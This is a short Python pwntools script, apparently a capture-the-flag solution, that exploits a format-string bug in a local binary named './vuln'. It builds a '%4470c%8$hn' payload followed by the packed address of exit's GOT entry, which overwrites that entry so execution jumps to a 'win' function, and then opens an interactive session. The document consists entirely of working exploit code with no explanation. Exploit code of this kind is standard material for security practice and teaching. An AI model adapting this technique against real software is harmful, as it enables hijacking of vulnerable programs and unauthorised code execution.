from pwn import *
p = process('./vuln')
e = ELF('./vuln')
win = e.symbols['win']
exit_got = e.got['exit']
payload = b'%4470c'
payload += b'%8$hn'
print(len(payload))
payload = payload.ljust(16, b'a')
print(win)
payload += p64(exit_got)
print(repr(payload))
p.send(payload)
p.interactive()